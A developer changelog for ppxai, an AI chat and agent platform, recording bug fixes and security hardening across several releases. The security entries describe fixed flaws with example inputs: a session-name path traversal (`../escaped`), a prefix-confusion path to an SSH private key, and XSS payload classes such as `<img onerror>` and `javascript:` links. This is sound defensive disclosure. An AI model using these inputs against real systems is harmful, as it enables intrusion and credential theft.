- **Orphan `assistant.tool_calls` no longer deletes the user's prompt (data loss).** When `SessionManager.validate_and_fix_alternation` strips a tail orphan `assistant.tool_calls` (its `tool` replies missing, e.g. a cancelled/interrupted tool), the now-trailing user was being dropped as an "unsent draft" — the recurring `DROPPED UNSENT USER PROMPT … 'What is the capital of France?'` log line was eating **real** prompts (the model had begun answering them via the removed `tool_calls`). The trailing-user drop now keeps an orphan-exposed user so the next turn re-answers it; a genuine mid-turn-saved draft is still dropped. (`engine/session.py`)
- **Orphan `assistant.tool_calls` no longer reaches strict providers mid-turn.** The alternation pre-flight runs once before the `chat_with_tools` loop, so an orphan created mid-turn could reach a strict provider on iterations 2+ and 400 with `"An assistant message with 'tool_calls' must be followed by tool messages … tool_call_ids did not have response"` (observed live on OpenAI `gpt-5.4-mini`). The orphan-strip pass is extracted to a module-level pure helper (`strip_orphan_tool_calls`) and applied to the **outbound** message copy before each in-loop provider call; session state is untouched so an in-flight tool round-trip is never destroyed. (`engine/session.py`, `engine/chat.py`)
- **Empty-content assistant turns are no longer persisted or sent (Item 44).** When the empty-response auto-retry budget exhausted, both chat loops persisted an empty-content `assistant` message (and left the synthetic retry nudge in history); on the next turn Perplexity Sonar rejected the resent empty turn with `{'message':'Message content was empty','type':'invalid_message'}` (400, verified live 2026-07-13). Root cause: nudge retries were treated as valid conversation turns rather than transient repair. Fixed structurally: `finalize_empty_response()` rolls back the transient nudge and coalesces empty content to a visible sentinel on every exhaustion path (unifying both loops with the already-correct tool-iteration path); a pure `strip_empty_assistant()` pass, wired into `validate_and_fix_alternation`, self-heals sessions saved by earlier builds that already carry an empty turn; and a composed `sanitize_outbound()` (orphan + empty passes) guards the wire copy at a single call site. Native tool-calling turns (empty text but `tool_calls` present) are preserved. (`engine/chat.py`, `engine/session.py`)
- **`/clear` left the status-bar `Ctx:` badge stale (Item 48) — fixed in all four clients.** `context_percentage` is refreshed by the engine's messages-changed fan-out, so `/clear`, `/compact`, session load and rollback all update it (engine + Rich). **ppxaide** gains the live `Ctx` badge with Rich-parity thresholds (`~` at ≥80%, `!` at ≥100%, hidden on an empty session). **Web + VSCode** now receive the value as a push: the terminal `stream_end` SSE event carries `context_percentage` in its metadata (additive — alongside the existing `usage`), and out-of-band changes (`/clear`, `/compact`, load) emit one discrete `state_sync` through the command envelope. The field is deliberately **not** in the `state_sync` whitelist — no per-message push traffic.
- **Clear buttons bypassed the command envelope.** The web Clear button, the VSCode Clear button, and the `ppxai.clearHistory` palette command called `POST /sessions/clear` directly, while a typed `/clear` went through `POST /command/clear`. The bespoke call discards the response body — which is where the envelope's `events[]` live — so server-pushed AppState had to be re-fetched by hand at each call site, and a missed one meant a stale badge (this is what kept Item 48's staleness alive in the buttons after the typed command was fixed). All three now dispatch `/clear` through the envelope, so pushed state updates itself; VSCode gained a single `clearConversation()` path shared by both entry points. The live E2E suite carries a regression fence asserting the button hits `POST /command/clear` and never `POST /sessions/clear`.
- **Config-error fail-safe was incomplete for `execution.run.grounding`.** When the config source itself could not be read, `get_execution_run_config()` still consulted the *legacy* `tools.web_search.oneshot_grounding` key — a second, still-readable source — so a box whose config failed to load could keep provider-native search ON while every other `execution.*` knob correctly fell back to off. Both keys now resolve to `false` when the config is unreadable (an absent `execution` block is still normal and resolves defaults as before). A capability must not survive the failure of the config that governs it.
- **Structured output silently disabled Gemini grounding** — a regression inside this cycle's own `response_format` fix. Suppressing Google Search grounding whenever *any* `response_format` was set generalized the function-declaration conflict (real, and documented at the top of `gemini.py`) to `response_schema`, which does not share it. Verified against the live API on `gemini-3.1-pro-preview` (2026-08-09): `google_search + response_mime_type` and `google_search + response_mime_type + response_schema` are **both accepted**; only function declarations conflict. The cost was worse than the bug it rode in on — a caller combining `response_format` with `execution.run.grounding` kept its JSON and quietly lost its search, where the original defect at least failed visibly. Affected web, VSCode and the `/v1/oneshot` consumers alike.
- **The browser terminal had no interactive shell.** No command history, no readline line editing, no tab completion — two independent bugs. `get_shell_config()` silently dropped `shell_bin` and `login_shell`, so an operator setting `tools.shell.shell_bin` (the coder deployment sets `/bin/bash` + login) was ignored; and the fallback landed on `/bin/sh`, which is dash on Debian/Ubuntu and has none of those features regardless of flags. Config now steers the terminal, the unset case prefers bash (config → `$SHELL` → bash → `/bin/sh`), and the PTY child launches interactive (`-i`) and login (`-l`) with a seeded writable `HISTFILE`, so history survives a fresh container HOME with no `.bashrc`.
- **Office preview 500'd when LibreOffice was present but could not render.** The Ubuntu LibreOffice **snap** runs under strict confinement and cannot read outside `$HOME`, so converting a file under `/tmp` fails *with exit code 0* — no output, no error signal. `_libreoffice_available()` said yes, the render produced nothing, and `/files/preview` raised a hard 500, breaking its documented "never 500 for a preview we can't rasterize" contract. Present-but-yielding-nothing now falls through to the same extracted-text degrade the LibreOffice-missing path uses, which helps any host with a confined or broken install, not just snap dev boxes. A new `libreoffice_can_read(dir)` capability probe replaces presence-checking in the tests.
- **Concurrent-run `web_search` cost misattribution.** The process-global, reset-on-read usage channel is replaced by a per-call `ContextVar` holder, so parallel requests no longer steal each other's search cost (affected interactive chat too).
- **`providers.<name>.web_search` was dead config.** The config loader's per-provider whitelist silently dropped the block, so the per-provider `preferred` override (documented since v1.13.4) had no effect for every file-loaded provider. It now survives the load — if your config carries such a block, it takes effect from this release (as an ordering; add `strict: true` for a pin).
- `load_config()` now passes the top-level `execution` block through (the whitelist silently dropped it).
- **Duplicated default literals replaced with the canonical constants** at four call sites (`commands/agent.py`, `engine/chat.py`, `server/routes/chat.py`) — `min_task_words`, `max_iterations` and `zombie_threshold` each hard-coded a fallback (`3`, `10`, `3`) beside the accessor rather than reading `DEFAULT_AGENT_*`. The literals matched their constants, so **no behavior changed**; the point is that they would have diverged silently the day a constant moved, in exactly the paths (`/auto` gating, the zombie circuit-breaker) where a wrong default is hardest to notice.

### Notes

- **Perplexity Sonar has relaxed the historical "messages must alternate" rule.** Verified live across all four Sonar models (2026-07-13): consecutive same-role, assistant-first, tool round-trips, and double-system are all accepted (200). The real recurring tools-chat 400 is the provider-agnostic orphan-`tool_calls` case above, not alternation. See `docs/lessons/perplexity-alternation-retired-orphan-toolcalls-is-real.md`.
- Tests: `tests/test_orphan_toolcalls_regression.py` (13) — prompt-preservation, genuine-draft-still-dropped, pure-helper, mid-loop-guard integration (orphan); pure strips + composition, self-heal on load, empty-strip-exposed trailing-user preservation, producer nudge-rollback + sentinel + narrow-guard (empty-content / Item 44).
- **Debt closed this cycle:** Item 48 (`Ctx:` badge), Item 52 (sealed-task egress gate), Item 53 (task execution profiles). The debt inventory was slimmed ~26%, with closed items archived to `docs/archive/DEBT-INVENTORY-CLOSED.md`. Items 54 and 55 (Gemini and OpenAI provider-fleet refresh) were filed.
- **Config migration direction:** ADR 0010 establishes `execution.*` as the third top-level config axis (alongside `providers.*` and `tools.*`). The keys introduced here — `execution.run.*`, `execution.profiles`, `execution.egress_ceiling`, `execution.collect` — are that axis landing incrementally. **Dual-read is the exception:** only `execution.run.grounding` falls back to a legacy key (`tools.web_search.oneshot_grounding`), and `tools.<tool>.egress` dual-reads the old `task_default_allow`. The `execution.task.*` move above is a **clean break with no dual-read** — see the migration table in *Config shape (BREAKING — ADR 0010)*.
- **Coder image:** rtk pinned 0.39.0 → 0.45.0. Verified as a drop-in — the musl tarball downloads, runs, and rewrites through the same `rtk hook check` interface the shell-wrapper framework uses, so the in-image binary and the engine-side rewrite hook stay lined up.

## [1.19.0] - 2026-07-12

Branch: `feature/v1.19.0`. Theme: **agent platform Stage 2 (ADR 0003)** — a durable, addressable `/v1/agent/*` background-run registry with a tool-capable sandboxed tier, plus the **`/task` command family** in web + VSCode, client bearer auth, and the surrounding hardening.

> ⚠️ **PREVIEW / EXPERIMENTAL — agents API in development, NOT sealed.** The tool-capable tier (`POST /v1/agent/task`) is **default-off** (`tools.agent.task_tier_enabled`) and sandboxed **in-process only** — OS-level isolation (ADR 0003 tier-d) and DNS-rebinding/TOCTOU egress defense are **deferred**. Treat `network.allow_outbound` allowlists as *trusted operator input*, **not** a boundary against hostile/untrusted input; do not expose `/v1/agent/task` to untrusted input in this release. The whole `/v1/agent/*` + `/v1/tokens` surface is **exempt from the v1 stability contract** until sealed (see `docs/api-gateway.md`). Full per-item caveats: `docs/release-notes-v1.19.0.md`.

The v1 API gateway shape (`POST /v1/oneshot`, bearer auth, response shape) is **preserved** for ppxai-sre and other consumers — all gateway changes are additive and default-off.

### Added

- **Agent platform Stage 2** (`engine/agent_runs.py` `AgentRunRegistry`, `server/routes/agent_v1.py`). Increments 1–9 + post-Inc-9 hardening §A–§N: run lifecycle (`POST /v1/agent/run`, `GET /v1/agent/runs[/<id>]`), background execution, `events.jsonl` + monitor SSE (`?live=1`, level/category filters), capability-grant tool allowlist (AC-1, `ScopedToolManager`), egress allowlist (AC-2, `engine/tools/network_policy.py`), budgets + cooperative cancel + conditional-resume checkpoint, `spawn_subagent` (N=1, depth=1, consent-gated), `/v1/tokens` + pluggable secret sources + per-run owner authz, and an AppState `background_agents` mirror. Two tiers locked at the URL level: `POST /v1/agent/run` (tool-free oneshot) vs `POST /v1/agent/task` (tool-capable, sandboxed).
- **`/task` command family (web + VSCode, build plan T1–T8a).** The tool-capable tier's client: `/task run "<desc>" --tools a,b,c [--spec name] [--skill name] [--allow host] [--provider p] [--model m] [--budget iters=,time=,tokens=] [--work-dir path] [--system "…"]` plus `ls`/`show`/`watch`/`cancel`/`respond`/`ack`/`resume`/`help`, entirely over the `/v1/agent/*` routes. Web: `TaskController`/`TaskRunView` extend the `/agentrun` controllers via duck-typed seams (grant/egress/budget chips, live events log, Cancel/Collect/Resume). VSCode (T8a): `taskController.ts` with verb/endpoint/status **parity sentinels** against the web client, a typed `/v1/agent/*` httpClient slice, and consent via native QuickPick. The TUI port (T8b) is **parked** pending a transport decision. See the new **[Task Agent User Guide](docs/task-agent-guide.md)**.
- **Run lifecycle (T5–T7).** Interactive consent parks (`waiting` state + resume token + `POST /runs/{id}/respond`, TTL fail-closed deny, consent card / QuickPick); two-phase termination (`completed_pending_ack` + `POST /runs/{id}/ack` → `finalized`, Collect button, lazy retention reaper); conditional interrupted-resume (`POST /runs/{id}/resume` gated on the `resume_refusal` decision matrix, restart-orphan sweep at registry construction, Resume button).
- **Spec files (T3):** `--spec <name>` under `tools.agent.sandbox.specs_dir` (`engine/agent_spec.py`; `.md` front-matter or `.json`), precedence request > spec > skill > `default_subagent`, ceiling-clamped (no shell, tier gate).
- **Skills (T4):** `--skill <name>` under `sandbox.skills_dir` (`engine/agent_skill.py`): `SKILL.md` grant + `references/` mounted into the run's read scope; skills compose.
- **Filesystem seal — `tools.agent.sandbox` (build plan T2).** Opt-in per-run read/write confinement: `FilesystemPolicy` (`engine/tools/filesystem_policy.py`) confines read-class tools to `read_paths.allow` (+ `skills_dir`/`specs_dir`/workdir) and write-class tools to a per-run workdir; deny-wins globs, boundary-anchored, symlink-escape safe, enforced at the `ScopedToolManager` chokepoint (off-scope → `path_denied` event). **Default `enforcement:"off"`** — non-breaking; the `container` sub-block schema is defined but inert (tier-d).
- **Per-run workdir intent:** `workdir` on `POST /v1/agent/task` — clients thread the session working dir (`--work-dir` overrides); unsealed default is `server.working_dir` → home (never the server launch dir); sealed runs keep their jail and flag `workdir_ignored`.
- **Client `/token` bearer management (Item 40):** `status|set|mint|clear` in web + VSCode — web `localStorage`, VSCode `SecretStorage` (shared with the "ppxai: Set API Token" palette entry); bearer scoped to `/v1/*`; 401s from agent verbs point at the fix.
- **Web `/agentrun` UX.** Background oneshot runs render into a right-panel `AgentRunView` (one pane per `run_id`); chat stays interactive; `/agentruns` lists runs. Logic in `web/shared/agent-run-controller.js`.
- **Opt-in oneshot grounding** (`tools.web_search.oneshot_grounding`, default off) — switches a *search-capable* provider into its own web search for `/v1/oneshot` + `/v1/agent/run` (Option A: no tool exposed, egress perimeter unchanged).
- **`gateway-smoke.py`** (`scripts/gateway-smoke.py`) — stdlib-only v1-surface acceptance for an installed binary: `/status`, `/v1/agent/runs`, `POST /v1/oneshot` shape, the `/v1/agent/run`→`completed` and `/v1/agent/task`→ack→`finalized` lifecycles; refuses to spawn over a held port. Wired into the build-install skill's step-8 acceptance.
- **`PPXAI_WEB_DIR`** env override (`server/routes/static.py`) — serve the web UI from a checkout during development without syncing `~/.ppxai/web`.
- New config provider: vLLM `Qwen3.6-27B-FP8-agent` (tops the self-hosted llm-eval tier at 93.6%).

### Changed

- `oneshot()` is now part of the `BaseProvider` contract (all four providers implement it); the v1 tier is provider-agnostic (dropped the `OpenAICompatibleProvider` isinstance guard). Non-streaming provider calls are offloaded via `asyncio.to_thread` so one agent run no longer starves the event loop.
- Agent-tier system-prompt framing (`compose_agent_system_prompt`) so a `/task` run uses only granted tools (fixes Perplexity native-search substitution).
- **Gemini:** google-genai unfrozen 1.56.0 → **2.11.0** (ceiling `<2.12.0`), KI-001 resolved via the benchmark gate; tool-schema sanitizer downgrades JSON Schema to Gemini's strict OpenAPI subset (`oneOf`→`anyOf`, list-type→nullable) so spawn-tool schemas no longer crash the request.
- **Gemini native tool loop (debt Item 41):** `_parse_function_call` threads a `tool_call_id` (synthesized when the SDK omits it) and `_convert_messages` maps the engine's native transcript onto Gemini's `function_call`/`function_response` parts (paired by function name) — activating `engine/chat.py`'s native pairing branch for Gemini instead of the synthetic "I'll use the X tool" text flattening. Dead `_filter_empty_parts` deleted. Benchmark gate 3× gemini-2.5-flash on 2.11.0: code editing 100/100/100, overall 80.7/72.6/73.8.
- **Desktop:** the web-UI installer is version-gated (`~/.ppxai/web/.installed-by` marker) — local web syncs survive relaunches instead of being clobbered on every desktop launch.
- Per-client completion gating: server-driven autocomplete no longer offers client-side commands (`/task`, `/token`, `/agentrun`) to clients that don't implement them.
- `command-dispatcher.js` stays a thin router; the agent-run feature was extracted to `agent-run-controller.js`.

### Fixed

- Egress SSRF guard: `NetworkPolicy.check()` denies an allowlisted host that resolves to loopback/private/link-local/reserved IPs and rejects bare/empty schemes (https-only). DNS-rebinding TOCTOU remains deferred to tier-d.
- Filesystem-jail fail-closed on missing/aliased paths; deny-glob basename matching; two sandbox escapes from an external review round closed.
- Cancel cascades to in-flight sub-agents; parent-cancel propagates to an awaited child within ~100ms.
- Loopback UI auth exemption + `/v1/agent/run` carve-out so the token-less local browser can use the safe tier while the owner-scoped monitor channels + `/v1/tokens` stay bearer-gated even on loopback; `X-Forwarded-For` spoofing of the loopback check closed.
- Item 24: non-vision image attach fails loud (send blocked, actionable error) instead of feeding a hallucination placeholder; a shell-CLI consumption route surfaces the on-disk path for OCR/convert.
- `AgentRunView` holds its render state and rebuilds on mount, so RightPanelFrame re-mounts (open/back-forward/focus) restore the result instead of wiping it; the `/task` live-log DOM is bounded, not just its backing array.
- AC-2 backend-coverage test (`TestBackendCoverage`, debt Item 37c) now scans `web.py` too and catches `{scheme}://` f-string hosts (`wttr.in`) a bare `https?://` regex missed.

### Security

- `/v1/agent/task` grants containing a shell tool are rejected (400) — a shell tool's egress can't be inspected by the host/path allowlist; only the deferred OS-isolation tier can contain it.
- Per-run owner-scoped authorization on monitor channels (`/events`, `/result`, `/artifacts`); sub-agents inherit the parent owner. **Known limitation:** see the in-process-sandbox preview caveat above.
- CORS wildcard (`*`) removed + Host-header validation added (debt u); microk8s multi-tenant deploy gains an ingress NetworkPolicy for cross-tenant isolation.

## [1.18.8] - 2026-06-14

Branch: `bugfix/v1.18.8`. Theme: **post-v1.18.7 code-review fixes** — cross-client `/files/*` parity (the original charter), plus a wave of correctness/security findings surfaced by parallel reviews and live desktop testing. No new features. The v1 API gateway (`POST /v1/oneshot`, bearer auth) and the `/command/*` envelope shape are **byte-identical to v1.18.7** — ppxai-sre's outlook-monitor and other consumers are unaffected.

### Security

- **Session-file path traversal.** `save()` wrote `sessions_dir/<name>.json` from a user-supplied name with no separator check, so `save("../escaped")` wrote outside the sessions directory; `load()` also trusted the JSON's internal `session_name`, letting a safe in-tree file poison the next autosave. New `_safe_session_name()` rejects separators / `..` / NUL (HTTP 400 on save; load falls back to the validated requested name). `ppxai/engine/session.py`, `tests/test_session_security.py`. Commit `de3b56d7`.
- **Stale attachment file-IDs after session load.** `load()` only reset the file store for directory sessions (and even then skipped the reset when there was no `uploads/`), so loading a text-only session left the *previous* session's attachment `file_id`s resolvable via `/files/serve/{id}` and `/files/preview/{id}`. The file store now resets on **every** load. `ppxai/engine/session_store.py` (`reset()`). Commit `de3b56d7`.
- **Corrupt load corrupting the file store.** `load()` rebuilt the file store *before* parsing `session.json`, so a corrupt file wiped the current store while keeping messages. JSON is now parsed first; the store is only touched after a valid parse. Commit `de3b56d7`.
- **`/files/image/` home confinement** (debt 27). `serve_image` still used `str(path).startswith(str(home_dir))` (the v1.18.7 fix `09eae96e` had migrated only `read_file`/`write_file`), so `/home/userEVIL` bypassed home confinement through the image route. Swapped to the component-wise `_within_tree()`. `tests/test_files_route.py::TestServeImageConfinement`. Commit `7fb83d8b`.

### Fixed

- **`/files/read` type-contract regression** (debt 25). v1.18.7 flipped `.csv`/`.xlsx` to `office_spreadsheet` base64 and `.pptx`/`.docx` to a 400 hint, but only the web single-click path was updated. `CodeEditorView` now refuses any non-`text` type (was image/pdf only) so spreadsheet base64 can't render as editor text / corrupt on save; the RPF stack gains an `office` viewType (round-trips `OfficeFileView`); the `typeof OfficeFileView !== 'undefined'` deploy-skew guard is dropped; VSCode `httpClient.readFile` gets the real `ReadFileResponse` union + branch-on-`type` warning. Commit `2a22807c`.
- **`/files/preview` forked routes unified** (debt 26). The path-based (`?path=`) and id-based (`/{file_id}`) routes had different JSON shapes and different LibreOffice-missing behavior (200 text_fallback vs hard 503). Collapsed onto one `render_office_preview()` helper: one shape (`type`/`kind`/`libreoffice_available` always present), always 200 + text_fallback (never 503), and legacy `.ppt`/`.doc` without LibreOffice return a typed message instead of a python-pptx/docx 500. Commit `579a2fe8`.
- **OfficeFileView blob-URL revoke race + attachment text_fallback** (debt 28 + follow-up). The attachment renderers leaked an object URL when the view unmounted before the preview fetch resolved (`disposed` guard added to both the app.js callers and `renderSlideNavInto`); chat-bubble attachments now degrade to extracted text (via a shared `renderTextFallbackInto`) like the file-tree path now that the route returns text_fallback; VSCode `chatPanel.ts` no longer writes a 200 JSON text_fallback into a `.png`/`.pdf`. Commits `ef17f748`, `84ee33c2`.
- **Cross-platform LibreOffice discovery.** The office-preview pipeline probed only `shutil.which("libreoffice")` and invoked the literal `libreoffice` — but macOS ships `soffice` inside `/Applications/LibreOffice.app` and adds nothing to PATH, so a plain `brew install --cask libreoffice` left office raster preview dead (users had to hand-create a symlink). New leaf `ppxai/common/libreoffice.py` resolves across platforms (PATH `libreoffice`/`soffice`, the macOS `.app` bundle, Windows Program Files, `PPXAI_LIBREOFFICE` override). The LibreOffice-missing web fallback now shows a formatted, platform-aware install card with a Download button. `tests/test_libreoffice_resolver.py`. Commit `9d1c7550`.
- **Session auto-restore landing on defaults.** The web client ignored the `auto_restore` config and always popped a `window.confirm()`; when that dialog was dismissed/suppressed the restore silently never fired and the session came back on fresh defaults (perplexity/sonar/no-tools) even though the engine restore path was correct. `/status` now exposes `auto_restore`, and the client honors `always`/`prompt`/`never` (`always` restores with no dialog). Commit `1fe60ea5`.
- **Command auto-route notice lost cross-client** (debt 30). `coding.py` `console.print`'d the "Auto-routed to <model>" notice, invisible to web/VSCode; it now rides in `AIResponseResult.content`. Commit `0f21cee1`.
- **Session-mutation hygiene** (debt 31). Alternation cleanup popped/appended `session.messages` directly, bypassing the AppState invalidation callback; routed through new `SessionManager` helpers. Commit `44bb5dea`.
- **Command envelope could carry non-JSON objects** (debt 32). `/load` stored raw `Message` dataclasses in `ConfirmationResult.details`; `to_dict()` now sanitizes via a recursive `_jsonsafe()`, with a guard test over every `CommandResult` subclass. Commit `439a0325`.

### Changed

- **`engine.completion` decoupled from `CommandFactory` internals** (debt 29 seed). Added the public `CommandFactory.iter_completion_specs()` snapshot; completion stops reading `_registry`/`_aliases`. The first-class `CompletionService` + AppState roster are designed in **ADR 0007** for v1.19.x. Commit `6a0a0a72`.
- **AGENTS.md model-hint corrections.** Fixed wrong tool/param names taught to models (`apply_patch` is `file_path`/`unified_diff` not `path`/`patch`; `read_file` is `filepath`; `edit_file`/`run_command` are not real tools), documented that hints are additive (broad globs stack with specific ones), and reworded Chain-of-Thought hints. Commit `17fabfc8`.

### Added

- **ADR 0007** — completion as a first-class injected service; command roster via AppState (Proposed, v1.19.x).

## [1.18.7] - 2026-06-13

Branch: `bugfix/v1.18.7`. Theme: **bugfix-class follow-up to v1.18.6** — a **critical multi-tenant auth fix** for the k8s session-manager (cross-user pod takeover), workspace file upload, repository hygiene, test-coverage backfill, one targeted web-client decomposition, model-catalog refresh to the 2026-05-31 generation, paperwork for two v1.20.x upstream asks surfaced by peer ppxai-sre RFCs, AND a structural fix to a long-standing file-tree office-doc preview regression (broken since v1.16.2). The v1 API gateway shape (`POST /v1/oneshot`, bearer auth) is **byte-identical to v1.18.6** — ppxai-sre's outlook-monitor and any other v1-gateway consumer is unaffected.

### Security

- **Critical: cross-user pod takeover in the multi-tenant k8s session-manager.** Until now the per-user ingress path `/s/<slug>/` had no per-request authorization — slugs are `firstname-lastname` (trivially enumerable), so any authenticated user could hit `/s/<other>/` and get full control of another user's pod (read/write their workspace, run shell as root, read chat history, pull shared provider keys). Fix (C1): on `POST /sessions`, after LDAP auth, set an HttpOnly+Secure+SameSite=Lax `coder_session` cookie `<slug>.<iat>.<hmac>` signed with `SESSION_SIGNING_KEY` (HMAC-SHA256, stdlib `hmac`, no new dep); a new `GET /authz` endpoint, called by ingress-nginx `auth_request` on every `/s/` request, verifies the HMAC + server-side expiry and `compare_digest`s the cookie slug against the URL slug — 401 on missing/forged/expired, **403 on slug mismatch (the attack)**. Optional live-session existence cross-check (`REQUIRE_LIVE_SESSION`, 5s TTL cache) so a torn-down session's cookie stops working immediately. Ingress is split so `/login` + `/api` stay on a separate unauth ingress (else login is chicken-and-egg). Commit `79fbdec4`.
- **Fail-closed startup.** The session-manager **refuses to start** if `SESSION_SIGNING_KEY` is unset or <32 bytes — a running-but-unsigned manager would mint forgeable cookies, silently defeating the C1 gate. Commit `79fbdec4`.
- **Pod hardening (H2).** Server pods run with a restricted `securityContext`. Commit `79fbdec4`.
- **Helm chart wires up C1/H2.** The hardened image already shipped the logic via `main.py`, but the Helm chart — the shareable deploy surface — had no manifests to wire it, so a Helm deployer would get auth silently unwired (or a fail-closed crash-loop). Adds `templates/secret-session-signing.yaml` (the HMAC signing-key secret; `helm template` **fails with a clear message** if `auth.sessionSigning.key` is unset/<32 chars and no `existingSecret` is given), `templates/networkpolicy.yaml`, and the session-manager deployment/ingress wiring. All generic + templated, leak-scanned (no hostnames, CIDRs, storage-class names, or keys). Commit `6f8c94d4`.
- **Quick-pass security test coverage** for the C1/H2 + LDAP auth surface (debt-inventory Item 3): 29 tests in `tests/test_session_manager_auth.py` — fail-closed startup, slug `../`/`/` path-escape neutralization, cookie HMAC (forged/tampered/expired/malformed rejection), the `/authz` cross-user-takeover gate (403 on mismatch), and LDAP hash/cache/fail-closed-on-bind-error. Verified real via mutation (neutering the `compare_digest` gate fails the cross-user test). Branch `feat/k8s-session-manager-tests`.
- **Web markdown-preview DOM-XSS hardening.** The web file-tree markdown preview rendered `marked.parse()` output straight into `innerHTML`; marked v11 emits raw HTML verbatim (no built-in sanitize), so previewing a `.md` carrying `<img onerror=…>`, `<script>`, or a `javascript:` link could execute script in the app origin — and in the multi-tenant deployment that script can call the authenticated `/files/*` routes to exfiltrate `~/.ssh`/`.env`. Now the parsed HTML runs through **DOMPurify 3.4.10** (vendored at `ppxai/web/lib/dompurify.min.js`, Apache-2.0/MPL-2.0, loaded before app code) before `innerHTML`; if either lib is unavailable the view fails safe to escaped plain text. Verified via jsdom that the four payload classes (`<img onerror>`, `<script>`, `javascript:` link, `<iframe>`) are neutralized while benign markup (bold/code/links/images) survives. `markdown-file-view.js::_renderMarkdown`.
- **File-route home-dir confinement: prefix-confusion fix.** `_resolve_safe_path` and `/files/write` gated home-tree access with `str(path).startswith(str(home_dir))`, which let a sibling sharing a name prefix (e.g. `/home/userEVIL/.ssh/id_rsa` vs `/home/user`) pass. Replaced with `_within_tree()`, a component-wise subtree test (`path == base or base in path.parents`) that also rejects ancestors. New unit tests in `tests/test_files_route.py::TestWithinTreeConfinement` (5 cases). `ppxai/server/routes/files.py`.
- **Upload symlink-write defense-in-depth.** `POST /files/upload` computes `dest = <checked-dir>/<basename>` then `open(dest, "wb")`. If `dest` was a pre-planted symlink pointing outside the allowed tree the write would follow it. The handler now rejects a symlinked destination with 403 (the security-checked parent is already canonical, so the basename symlink was the only residual escape). New tests in `tests/test_files_upload.py::TestSymlinkedDestination`. `ppxai/server/routes/files.py`.
- **`AUTH_MODE=stub` loud startup warning.** Stub mode (the default) issues a valid signed cookie for any username with no password — the C1 gate then enforces cookie integrity but cannot enforce identity, so it is POC/dev only. The session-manager now logs an unmistakable startup `WARNING` when `AUTH_MODE=stub`, directing operators to set `AUTH_MODE=ldap` for any multi-tenant/production deployment. `deploy/images/session-manager/main.py`.

### Configurable

- **`file_tree.ignore_dirs`** in `ppxai-config.json`. The directory-name set the web file tree, `/files/list`, `/files/search`, and `/files/tree` skip — promoted from the hard-coded `IGNORE_DIRS` constant in `ppxai/server/routes/files.py:22` to a user-overridable config list. Default unchanged (`.git`, `node_modules`, `__pycache__`, `.venv`, `venv`, `.tox`, `dist`, `build`, `.eggs`, `.mypy_cache`). REPLACE semantics: your list is used verbatim — drop an entry to unhide that directory (e.g. remove `venv` to see virtualenv dirs in the sidebar), or set to `[]` to disable hiding entirely. Read at request time so config changes take effect without server restart. Note: the TUI completer / commands at `ppxai/commands/utility.py:35` keep their own constant (not in v1.18.7 scope; touching the TUI surface would broaden test impact unnecessarily). 11 new tests in `tests/test_file_tree_ignore_config.py`. Commit `40dda5ca`.

### Fixed

- **File-tree office-doc preview regression** (broken since v1.16.2). Clicking `.pptx` / `.ppt` / `.docx` / `.doc` / `.xlsx` / `.xls` / `.csv` in the web sidebar file tree showed "Failed to load: Cannot read binary file" instead of a preview. Root cause: `PpxaiApp.displayFileFromEvent` in `ppxai/web/app.js` had no office-format branch — office clicks fell through to `CodeEditorView`, which called `/files/read`, got `UnicodeDecodeError` → 400, and rendered the error string. Fix is structural across three commits (`60d57037`, `330acb60`, `62f485eb`) — see Added + Changed below.

- **Office-document tool resolution + cache invalidation.** The PDF/Excel/PPTX/DOCX tools now resolve attachments by both `file_id` and path, route artifacts through `SessionFileStore`, and invalidate the preview cache correctly when a file changes. Commit `c110b05a`.

- **PDF/Excel/PPTX tools now log when they silently fail to register.** The document-tool families are gated on the `[data]` extras (`python-pptx`, `pypdf`, `openpyxl`); when those packages are absent, `register_tools()` returned `False` and the caller swallowed it via a bare `except Exception: pass`, so the engine started healthy with the tools simply absent — no log, no warning — and the model fell back to ad-hoc shell scripts that failed with the same missing dep. Now a `logger.warning` fires on the `False` return (with the `pip install 'ppxai[data]'` hint) and on unexpected exceptions. Commit `29cb2556`.

### Added

- **`POST /files/upload` + file-tree drag-drop for workspace uploads.** Drag a file onto the web file tree (or use the new **⬆ Upload** button) to write it into the working directory. New multipart endpoint with the same `_resolve_safe_path` security check as the other file routes. Commit `2f70864f` (button label `c0e7e70c`).

- **`write_file` builtin tool.** Closes the gap where the validator could hint at a write but no first-class write tool existed; `write_file` returns `{bytes_written, ...}`. Commit `59470546`.

- **`/files/preview?path=` server endpoint** (path-based office-doc preview). Counterpart to the existing `/files/preview/{file_id}` route — accepts a working-dir-relative or absolute path instead of a SessionFileStore file_id, so the file-tree click path (files browsed in the sidebar were never registered with the store) can finally serve them. Same renderer (LibreOffice via `render_pptx_slides` / `convert_docx_to_pdf`); cache lives separately at `~/.ppxai/.preview-cache/<sha256(path)>/` so browse-only previews don't pollute the attached-file cache. LibreOffice-missing fallback returns JSON `{type: "text_fallback", content: "<markdown>", ...}` via `extract_pptx_slide_text` (new public helper) / `_extract_docx_text`. Commit `60d57037`.

- **`/files/download?path=` server endpoint.** Streams raw bytes with `Content-Disposition: attachment; filename="<basename>"` so browsers fire their native download dialog. Reuses the same `_resolve_safe_path` security check as `/files/read` + `/files/preview` (working_dir tree OR home_dir tree). Companion to the new download buttons in the file-tree rows + BaseView toolbar. Commit `60d57037`.

- **`OfficeFileView`** (`ppxai/web/components/views/office-file-view.js`). New BaseView subclass with three rendering branches: spreadsheet (xlsx/xls/csv via SheetJS client-side, sheet tabs + DataTableViewer per sheet), presentation (pptx/ppt with built-in slide nav + keyboard support), word (docx/doc PDF iframe). LibreOffice-missing path renders extracted text inline with an install-LibreOffice note. Static render helpers (`renderSheetJsInto`, `renderSlideNavInto`, `renderDocxPdfInto`) are shared with the chat-attachment renderers in `app.js` — one rendering implementation, two entry points. Commit `330acb60`, dispatcher wiring + dedupe in `62f485eb`.

- **Download buttons in every file-backed view + file tree.** File-tree rows show a `⬇` icon on hover/focus that triggers a native browser download via `Content-Disposition: attachment`; every BaseView subclass toolbar (image/pdf/markdown/data/office, plus code-editor in view mode) shows a `⬇ Download` button. One handler (`PpxaiApp.onFileDownload`), two call sites — uses a hidden `<a download>` click rather than `window.location` so the URL's Content-Disposition fires the dialog without navigating away. Commit `330acb60`.

- **`BaseView._renderToolbar` + `_wireDownloadButton` helpers.** Pre-v1.18.7 every view subclass wrote `<div class="rpf-view-toolbar">…</div>` literally inline, so adding a shared button needed surgery in every view. The helper centralises the shape: subclasses pass type-specific info text + extras; base assembles toolbar with download button when `getPath()` is non-null. 5 existing views (image/pdf/markdown/data/code-editor) retrofitted; behavior preserved. Commit `330acb60`.

